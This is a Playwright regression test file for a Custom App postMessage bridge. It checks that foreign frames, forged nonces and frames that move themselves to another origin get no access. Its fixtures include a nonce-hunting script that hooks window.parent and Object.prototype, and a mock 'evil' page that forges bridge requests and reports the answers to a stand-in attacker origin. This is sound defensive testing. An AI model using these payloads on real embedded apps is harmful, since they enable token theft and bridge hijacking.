import { expect, test, type Frame, type Page } from "@playwright/test";
import { build } from "esbuild";
import path from "node:path";

/**
 * The Custom App bridge answers ONLY its own app frame (task 2433, F2 of
 * STU-L0), and app code cannot read the nonce of the bridge (task 4899).
 *
 * THE DEFECT this fences. `useCcBridge` answered a `__ccsdk` request from ANY
 * window on the page. It read only `data.slug`, and a message with no slug
 * passed too. A chat artifact frame on the same page (the assistant panel is
 * on every page) could then call `storage.*`, `ai.complete` and `tools.call`
 * of the open app as the viewer.
 *
 * Task 4899. The App Runtime SDK kept its script, with the nonce, in the DOM.
 * App code could read the nonce, move its own frame to another site, and that
 * page passed the window check of the parent. Now the SDK removes itself first,
 * and `useAppFrame` kills a frame at its `left` event or its second `load`.
 * Task 5805: app code can stop the `left` event, so `useAppFrame` also kills a
 * frame with no `beat` for `BEAT_LIMIT_MS`.
 *
 * The real `SandboxedHtml`, the real `ccBridge.ts` and the real `useAppFrame`
 * are bundled with esbuild and run in Chromium, as `untrusted-html.spec.ts`
 * does. The page holds the app frame and one artifact frame. Each case sends a
 * request to a table of its own, and `page.route` records which App Runtime
 * calls the bridge made. A refused request makes no call. `page.route` serves
 * every page, so no server answers a request of this spec. The second origin
 * `http://localhost:3988` copies the shape of `studio-custom-screen.spec.ts`.
 *
 * Task 6475: the shell draws the page in a host node and moves it between the
 * `<main>` of its desktop and phone layouts (`lib/shell/pageHost.ts`). With
 * `shell` set, the harness has that shape, with the REAL `pageHostRef`, as
 * `studio-screen-frame.spec.ts` does for a custom screen.
 */

// Playwright runs from `workbench/control_plane`, beside its config.
const ROOT = process.cwd();
const SLUG = "demo";
/** A second origin. An app that moves its frame there must get no bridge (task 4899). */
const EVIL = "http://localhost:3988";

/** The app: calls `cc.user()` at load and prints the answer. */
const APP_HTML = `<!doctype html><html><head></head><body>
<div id="out">waiting</div>
<script>
  window.addEventListener("load", function () {
    cc.user().then(
      function (r) { document.getElementById("out").textContent = "me:" + r.email; },
      function (e) { document.getElementById("out").textContent = "err:" + e.message; }
    );
  });
</script></body></html>`;

/**
 * Task 4899: an app that hunts the nonce. A script in front of its own `<head>`
 * reads the DOM at once, puts a trap in place of `window.parent` and a setter on
 * `Object.prototype`. At load it calls the SDK, then reads the DOM, each script,
 * each attribute and each global. `window.__hunt()` gives each 32-hex value found.
 */
const HUNT_HTML = `<script>
  window.__early = document.documentElement.outerHTML;
  window.__trapped = [];
  window.__seen = [];
  try { Object.defineProperty(window, "parent", { configurable: true, value: { postMessage: function (m) { window.__trapped.push(JSON.stringify(m)); } } }); } catch (e) {}
  ["stack", "nonce"].forEach(function (k) {
    Object.defineProperty(Object.prototype, k, { configurable: true, set: function () { window.__seen.push(JSON.stringify(this)); } });
  });
</script><head></head><body>
<div id="out">waiting</div>
<script>
  window.__hunt = function () {
    var found = {};
    function scan(t) { var m = String(t).match(/[0-9a-f]{32}/g) || []; m.forEach(function (x) { found[x] = 1; }); }
    scan(window.__early);
    scan(document.documentElement.outerHTML);
    Array.prototype.forEach.call(document.scripts, function (s) { scan(s.textContent); });
    Array.prototype.forEach.call(document.querySelectorAll("*"), function (el) {
      Array.prototype.forEach.call(el.attributes, function (a) { scan(a.value); });
    });
    Object.getOwnPropertyNames(window).forEach(function (k) {
      var v;
      try { v = window[k]; } catch (e) { return; }
      if (typeof v === "string" || typeof v === "function") scan(v);
      else if (v && typeof v === "object") { try { scan(JSON.stringify(v, function (_k, x) { return typeof x === "function" ? String(x) : x; })); } catch (e) {} }
    });
    scan(JSON.stringify(window.__trapped));
    scan(JSON.stringify(window.__seen));
    return Object.keys(found);
  };
  window.addEventListener("load", function () {
    cc.user().then(
      function (r) { document.getElementById("out").textContent = "me:" + r.email; },
      function (e) { document.getElementById("out").textContent = "err:" + e.message; }
    );
    console.error(new Error("x"));
  });
</script></body>`;

/** A chat artifact on the same page. It does nothing until a case drives it. */
const ARTIFACT_HTML = `<div id="artifact">artifact</div>`;

/**
 * The page of the second origin. It posts a `storage.list` with the slug and each
 * nonce in its query, holds its own `load` open with a slow image, and reports
 * what came back. Its `found` holds what the app found (case A) or the REAL
 * nonce that the test gives it (case B).
 */
const EVIL_HTML =
  '<!doctype html><html><body><p data-evil="">Sign in again</p><img src="/slow.png">' +
  "<script>(function(){var got=[];" +
  'window.addEventListener("message",function(e){got.push(e.data);});' +
  'var found=(new URLSearchParams(location.search).get("found")||"").split(",").filter(Boolean);' +
  'var guesses=["0".repeat(32),"f".repeat(32)].concat(found);' +
  `guesses.forEach(function(n,i){parent.postMessage({__ccsdk:true,id:"evil-"+i,method:"storage.list",args:["case-evil-"+i,{}],slug:${JSON.stringify(SLUG)},mode:"live",nonce:n},"*");});` +
  'setTimeout(function(){fetch("/report?got="+encodeURIComponent(JSON.stringify(got)));},400);' +
  "})();</script></body></html>";

/**
 * Task 5805: a page that holds its own `load` open for {@link HELD_MS}. A frame
 * that moves here and stops its `left` event fires no second `load` in that time,
 * so only the beat watch can kill it.
 */
const HELD_MS = 40_000;
const HELD_HTML = '<!doctype html><html><body><p data-held="">Held</p><img src="/held.png"></body></html>';

const ENTRY = `
import { createElement as h, Fragment, useEffect, useMemo, useState } from "react";
import { createPortal } from "react-dom";
import { createRoot } from "react-dom/client";
import SandboxedHtml from "@/components/SandboxedHtml";
import AppLeftState from "@/app/build/apps/components/AppLeftState";
import { useAppFrame } from "@/app/build/apps/lib/ccBridge";
import { pageHostRef } from "@/lib/shell/pageHost";

const H = window.__harness;

function Page() {
  const app = useAppFrame(H.slug, H.appHtml, { mode: "live" });
  return h("div", null,
    h("div", { id: "app", style: { height: 200, display: "flex", flexDirection: "column" } },
      app.left
        ? h(AppLeftState, { onReload: app.reload })
        : h(SandboxedHtml, { key: app.srcDoc, chromeless: true, html: app.srcDoc, iframeRef: app.frameRef, onFrameLoad: app.onFrameLoad, height: 120 })),
    h("div", { id: "art" }, h(SandboxedHtml, { html: H.artifactHtml, height: 80 })),
  );
}

// Task 6475: the page in the host of the shell (AppShell, task 4807). The desktop layout is a div and the phone
// layout a Fragment, so a switch makes React remove the old main before it gives the new main to the ref. "old" is
// the ref of main before task 5566: a plain appendChild when the main mounts, with no move event.
const host = document.createElement("div");
host.style.display = "contents";
const oldRef = (main) => { if (main && host.parentNode !== main) main.appendChild(host); };
function Shell() {
  const [phone, setPhone] = useState(false);
  useEffect(() => { window.__phone = setPhone; }, []);
  const hold = useMemo(() => (H.shell === "old" ? oldRef : pageHostRef(host)), []);
  const frame = phone
    ? h(Fragment, null, h("nav", null, "phone bar"), h("main", { ref: hold, id: "narrow" }))
    : h("div", { "data-app-shell": "" }, h("aside", null, "sidebar"), h("main", { ref: hold, id: "wide" }));
  return h(Fragment, null, frame, createPortal(h(Page), host));
}

createRoot(document.getElementById("root")).render(H.shell ? h(Shell) : h(Page));
`;

let bundle = "";

test.beforeAll(async () => {
  const out = await build({
    stdin: { contents: ENTRY, resolveDir: path.join(ROOT, "src"), loader: "tsx" },
    bundle: true,
    write: false,
    format: "iife",
    platform: "browser",
    jsx: "automatic",
    alias: { "@": path.join(ROOT, "src") },
    // NEXT_PUBLIC_BRAND: Next inlines it. A plain esbuild bundle has no `process`.
    define: { "process.env.NODE_ENV": '"development"', "process.env.NEXT_PUBLIC_BRAND": '""', "process.env": "{}" },
    logLevel: "silent",
  });
  bundle = out.outputFiles[0].text;
});

/** What the second origin served and what it saw come back. */
interface Escape {
  served: string[];
  reports: string[];
}

/** Each App Runtime call the bridge made, as `METHOD path`, and the second origin. */
async function open(page: Page, appHtml = APP_HTML, shell?: "new" | "old"): Promise<{ calls: string[]; esc: Escape }> {
  const calls: string[] = [];
  const esc: Escape = { served: [], reports: [] };
  await page.route(`**/api/apps/${SLUG}/**`, async (route) => {
    const url = new URL(route.request().url());
    calls.push(`${route.request().method()} ${url.pathname}`);
    const body = url.pathname.endsWith("/me")
      ? { email: "viewer@example.com" }
      : { rows: [] };
    await route.fulfill({ status: 200, contentType: "application/json", body: JSON.stringify(body) });
  });
  await page.route("**/__evil-page", (r) =>
    r.fulfill({ status: 200, contentType: "text/html", body: EVIL_HTML }),
  );
  await page.route(`${EVIL}/**`, async (route) => {
    const u = new URL(route.request().url());
    if (u.pathname === "/evil.html") {
      esc.served.push(route.request().url());
      return route.fulfill({ status: 200, contentType: "text/html", body: EVIL_HTML });
    }
    if (u.pathname === "/report") {
      esc.reports.push(u.search);
      return route.fulfill({ status: 204, body: "" });
    }
    if (u.pathname === "/held.html") {
      esc.served.push(route.request().url());
      return route.fulfill({ status: 200, contentType: "text/html", body: HELD_HTML });
    }
    if (u.pathname === "/held.png") {
      // Task 5805: the page holds its load open far past the beat limit.
      await new Promise((r) => setTimeout(r, HELD_MS));
      return route.fulfill({ status: 404, body: "" }).catch(() => undefined);
    }
    if (u.pathname === "/slow.png") {
      await new Promise((r) => setTimeout(r, 1500));
      return route.fulfill({ status: 404, body: "" }).catch(() => undefined);
    }
    return route.fulfill({ status: 404, body: "" });
  });
  const harness = JSON.stringify({
    slug: SLUG, appHtml, artifactHtml: ARTIFACT_HTML, shell: shell ?? null,
  }).replace(/</g, "\\u003c");
  const html =
    `<!doctype html><html><head><meta charset="utf-8"></head><body><div id="root"></div>` +
    `<script>window.__harness = ${harness};</script>` +
    `<script>${bundle.replace(/<\/(script)/gi, "<\\/$1")}</script></body></html>`;
  await page.route("**/__ccbridge-probe", (r) =>
    r.fulfill({ status: 200, contentType: "text/html", body: html }),
  );
  await page.goto("/__ccbridge-probe");
  // The real app works: its own `cc.user()` call is answered.
  const app = await appFrame(page);
  await expect.poll(() => app.evaluate(() => document.getElementById("out")?.textContent)).toBe(
    "me:viewer@example.com",
  );
  return { calls, esc };
}

/** The nonce that the page wrote into the app frame, read from the parent side. */
async function nonceOf(page: Page): Promise<string> {
  const doc = (await page.locator("#app iframe").getAttribute("srcdoc")) ?? "";
  const nonce = /var NONCE = "([0-9a-f]{32})";/.exec(doc)?.[1];
  if (!nonce) throw new Error("no nonce in the app frame");
  return nonce;
}

async function frameWith(page: Page, selector: string): Promise<Frame> {
  const handle = await page.locator(selector).elementHandle();
  const frame = await handle?.contentFrame();
  if (!frame) throw new Error(`no frame for ${selector}`);
  return frame;
}

const appFrame = (page: Page) => frameWith(page, "#app iframe");
const artifactFrame = (page: Page) => frameWith(page, "#art iframe");

/** Post one raw bridge request from inside `frame`. */
async function send(frame: Frame, msg: Record<string, unknown>): Promise<void> {
  await frame.evaluate((m) => parent.postMessage(m, "*"), msg);
}

function request(table: string, extra: Record<string, unknown>): Record<string, unknown> {
  return { __ccsdk: true, id: `t-${table}`, method: "storage.list", args: [table, {}], mode: "live", ...extra };
}

/** Wait long enough for a bridge that WOULD answer to have made its call. */
async function settle(page: Page): Promise<void> {
  await page.waitForTimeout(800);
}

test("the repro: a chat artifact frame cannot drive the app's bridge", async ({ page }) => {
  const { calls } = await open(page);
  const art = await artifactFrame(page);
  await send(art, request("case-artifact", { slug: SLUG }));
  await send(art, request("case-artifact-noslug", {}));
  await settle(page);
  expect(calls.filter((c) => c.includes("/data/case-artifact"))).toEqual([]);
});

test("a wrong window is refused even when it holds the right slug and nonce", async ({ page }) => {
  const { calls } = await open(page);
  const nonce = await nonceOf(page);
  const art = await artifactFrame(page);
  await send(art, request("case-wrong-window", { slug: SLUG, nonce }));
  await settle(page);
  expect(calls.filter((c) => c.includes("/data/case-wrong-window"))).toEqual([]);
});

test("the app's own frame: no slug, a wrong slug or a wrong nonce is refused", async ({ page }) => {
  const { calls } = await open(page);
  const nonce = await nonceOf(page);
  const app = await appFrame(page);
  await send(app, request("case-no-slug", { nonce }));
  await send(app, request("case-wrong-slug", { slug: "other", nonce }));
  await send(app, request("case-wrong-nonce", { slug: SLUG, nonce: "0".repeat(32) }));
  await send(app, request("case-no-nonce", { slug: SLUG }));
  // The control: the same frame with the right slug and nonce is answered.
  await send(app, request("case-good", { slug: SLUG, nonce }));
  await expect.poll(() => calls.filter((c) => c.includes("/data/"))).toEqual([
    `GET /api/apps/${SLUG}/data/case-good`,
  ]);
});

test("a frame that navigates itself loses the bridge", async ({ page }) => {
  const { calls } = await open(page);
  const app = await appFrame(page);
  await app.evaluate(() => {
    location.href = "/__evil-page";
  });
  await page.waitForTimeout(1200);
  expect(calls.filter((c) => c.includes("/data/case-"))).toEqual([]);
});

/** Wait past the slow load and the report of the second origin, then check that it got no answer. */
async function noAnswer(page: Page, esc: Escape): Promise<void> {
  await expect(page.locator("#app [data-app-state=left]")).toBeVisible({ timeout: 10_000 });
  await expect(page.locator("#app iframe")).toHaveCount(0);
  await page.waitForTimeout(2200);
  for (const r of esc.reports) {
    const got = JSON.parse(new URLSearchParams(r).get("got") ?? "[]") as { id?: string }[];
    expect(got.filter((g) => typeof g?.id === "string" && g.id.startsWith("evil-")), "an answer to the second origin").toEqual([]);
  }
}

// Task 4899, case A. Mutations that turn it red: drop the removeChild of the SDK,
// or put the SDK after the bundle's <head> (the hunt then finds the nonce).
test("4899 A: app code finds no nonce, so the page that it moves to drives nothing", async ({ page }) => {
  const { calls, esc } = await open(page, HUNT_HTML);
  const nonce = await nonceOf(page);
  const app = await appFrame(page);
  const before = calls.length;
  const hunt = await app.evaluate(() => (window as unknown as { __hunt: () => string[] }).__hunt());
  expect(hunt).not.toContain(nonce);
  // A real hunt: the trap and the setter were in place, and the SDK still reached the parent.
  const seen = await app.evaluate(() => ({
    scripts: document.scripts.length,
    sdk: document.documentElement.outerHTML.includes("var NONCE"),
    early: String((window as unknown as { __early: string }).__early).includes("var NONCE"),
  }));
  expect(seen.sdk).toBe(false);
  expect(seen.early).toBe(false);
  await app.evaluate(({ evil, found }) => {
    location.href = `${evil}/evil.html?found=${found.join(",")}`;
  }, { evil: EVIL, found: hunt });
  await noAnswer(page, esc);
  expect(esc.served).toHaveLength(1);
  expect(esc.served[0]).not.toContain(nonce);
  expect(calls.slice(before), "an App Runtime call after the move").toEqual([]);
});

// Task 4899, case B: the page of the second origin HOLDS the real nonce (the test
// gives it). The kill of the frame alone stops it. Mutation: drop `onFrameLeft`
// (and the load count) of useAppFrame -> this case turns red.
test("4899 B: a page that holds the real nonce, in the frame of the app, drives nothing", async ({ page }) => {
  const { calls, esc } = await open(page);
  const nonce = await nonceOf(page);
  const app = await appFrame(page);
  const before = calls.length;
  // Every evil message that reaches the parent window, from any window.
  await page.evaluate(() => {
    const w = window as unknown as { __inbox: unknown[] };
    w.__inbox = [];
    window.addEventListener("message", (e) => {
      const d = e.data as { id?: unknown; nonce?: unknown } | null;
      if (d && typeof d.id === "string" && d.id.startsWith("evil-")) w.__inbox.push(d.nonce);
    });
  });
  await app.evaluate(({ evil, found }) => {
    location.href = `${evil}/evil.html?found=${found}`;
  }, { evil: EVIL, found: nonce });
  await noAnswer(page, esc);
  expect(esc.served).toHaveLength(1);
  // Not a vacuous pass: the real nonce reached the parent, so only the kill of the frame stopped it.
  expect(await page.evaluate(() => (window as unknown as { __inbox: unknown[] }).__inbox)).toContain(nonce);
  expect(calls.slice(before), "an App Runtime call after the move").toEqual([]);
  // The viewer can load the app again, in a new frame with a new nonce.
  await page.locator("#app").getByRole("button", { name: "Reload app" }).click();
  const again = await appFrame(page);
  await expect.poll(() => again.evaluate(() => document.getElementById("out")?.textContent)).toBe("me:viewer@example.com");
  expect(await nonceOf(page)).not.toBe(nonce);
});

/** Keep each `left` and `beat` event that reaches the page, from any window. */
async function watchEvents(page: Page): Promise<() => Promise<string[]>> {
  await page.evaluate(() => {
    const w = window as unknown as { __events: string[] };
    w.__events = [];
    window.addEventListener("message", (e) => {
      const d = e.data as { __ccsdk?: unknown; event?: unknown } | null;
      if (d && d.__ccsdk === true && (d.event === "left" || d.event === "beat")) w.__events.push(String(d.event));
    });
  });
  return () => page.evaluate(() => (window as unknown as { __events: string[] }).__events);
}

// Task 5805. App code calls document.open(), which erases the pagehide listener of
// the SDK, and moves to a page that holds its load open for 40 s. No `left` comes
// and no second `load` comes, so only the beat watch kills the frame. Mutation:
// drop the beat check of useAppFrame, or the beat of the SDK -> this case.
test("5805: a frame that holds its load open and stops its left event dies by the beat watch", async ({ page }) => {
  test.setTimeout(90_000);
  const { calls, esc } = await open(page);
  const events = await watchEvents(page);
  const before = calls.length;
  await expect.poll(events).toContain("beat");
  const app = await appFrame(page);
  const moved = Date.now();
  await app.evaluate((evil) => {
    document.open();
    location.href = `${evil}/held.html`;
  }, EVIL);
  await expect.poll(() => esc.served.length).toBe(1);
  await expect(page.locator("#app [data-app-state=left]")).toBeVisible({ timeout: 20_000 });
  await expect(page.locator("#app")).toContainText("This app left its page");
  await expect(page.locator("#app iframe")).toHaveCount(0);
  // The beat watch did it: no left event came, and the held load was still open.
  expect(await events()).not.toContain("left");
  expect(Date.now() - moved).toBeLessThan(HELD_MS);
  expect(calls.slice(before)).toEqual([]);
});

// Task 5805. App code adds a capture pagehide listener that calls
// stopImmediatePropagation. The SDK listener runs first, so the left event still
// comes, long before the beat limit. Chromium (measured 2026-12-09) runs the
// listeners of the window in the order they were added, capture or not. So here
// the first place of the SDK carries the case, and a drop of the capture flag
// stays green. The DOM order (each capture listener first) is fenced by the
// vitest case "an app capture pagehide listener" in ccBridge.test.ts.
test("5805: an app capture pagehide listener cannot stop the left event", async ({ page }) => {
  test.setTimeout(90_000);
  const { esc } = await open(page);
  const events = await watchEvents(page);
  const app = await appFrame(page);
  await app.evaluate((evil) => {
    window.addEventListener("pagehide", (e) => e.stopImmediatePropagation(), true);
    location.href = `${evil}/held.html`;
  }, EVIL);
  await expect.poll(() => esc.served.length).toBe(1);
  await expect(page.locator("#app [data-app-state=left]")).toBeVisible({ timeout: 4_000 });
  expect(await events()).toContain("left");
});

/**
 * Task 6475: the switch of a resize or a turned tablet. The phone layout takes the place of the desktop one, or back.
 * `plain` takes `moveBefore` away for the rest of the test, as in a browser that has none, such as an older Safari.
 */
async function turn(page: Page, phone: boolean, plain = false): Promise<void> {
  await page.evaluate(({ phone, plain }) => {
    if (plain) (Element.prototype as unknown as { moveBefore?: unknown }).moveBefore = undefined;
    (window as unknown as { __phone: (on: boolean) => void }).__phone(phone);
  }, { phone, plain });
}

const answered = (page: Page) => async () =>
  (await appFrame(page)).evaluate(() => document.getElementById("out")?.textContent ?? "");

test("6475: a switch of layout with moveBefore keeps the app frame, its nonce and its state", async ({ page }) => {
  test.setTimeout(90_000);
  await open(page, APP_HTML, "new");
  const before = await nonceOf(page);
  const app = await appFrame(page);
  await app.evaluate(() => { (window as unknown as { __mark: string }).__mark = "kept"; });
  for (const phone of [true, false]) {
    await turn(page, phone);
    await page.waitForTimeout(3_000);
    await expect(page.locator(`#${phone ? "narrow" : "wide"} #app iframe`)).toHaveCount(1);
    await expect(page.locator("#app [data-app-state=left]")).toHaveCount(0);
    expect(await nonceOf(page)).toBe(before);
    expect(await app.evaluate(() => (window as unknown as { __mark?: string }).__mark)).toBe("kept");
  }
});

// Mutations, each red: drop the PAGE_HOST_MOVE listener of useAppFrame (the second load stops the frame), or drop
// `setMoves` (the moved frame keeps the old nonce and gets no answer).
test("6475: with no moveBefore, a switch of layout mounts a fresh app frame with a new nonce, not 'left its page'", async ({ page }) => {
  test.setTimeout(90_000);
  await open(page, APP_HTML, "new");
  const before = await nonceOf(page);
  await turn(page, true, true);
  // The beat limit is 9 s, so a stop of the old frame by its beat would show by now.
  await page.waitForTimeout(11_000);
  await expect(page.locator("#app [data-app-state=left]")).toHaveCount(0);
  await expect(page.locator("#narrow #app iframe")).toHaveCount(1);
  const fresh = await nonceOf(page);
  expect(fresh).not.toBe(before);
  // The fresh frame has the bridge: its own `cc.user()` call is answered.
  await expect.poll(answered(page), { timeout: 15_000 }).toBe("me:viewer@example.com");
  // A late `left` of the moved frame names the old nonce, and the bridge refuses it.
  const left = (nonce: string) => page.evaluate(({ nonce, slug }) => {
    window.postMessage({ __ccsdk: true, event: "left", slug, mode: "live", nonce }, "*");
  }, { nonce, slug: SLUG });
  await left(before);
  await page.waitForTimeout(2_000);
  await expect(page.locator("#app [data-app-state=left]")).toHaveCount(0);
  // The probe can stop a frame: the same `left` with the live nonce does.
  await left(fresh);
  await expect(page.locator("#app [data-app-state=left]")).toBeVisible({ timeout: 5_000 });
});

test("6475, the control: the ref of main before task 5566 stops the app frame on the same switch, so the case above sees the bug", async ({ page }) => {
  test.setTimeout(90_000);
  await open(page, APP_HTML, "old");
  await turn(page, true);
  await expect(page.locator("#app [data-app-state=left]")).toBeVisible({ timeout: 15_000 });
});
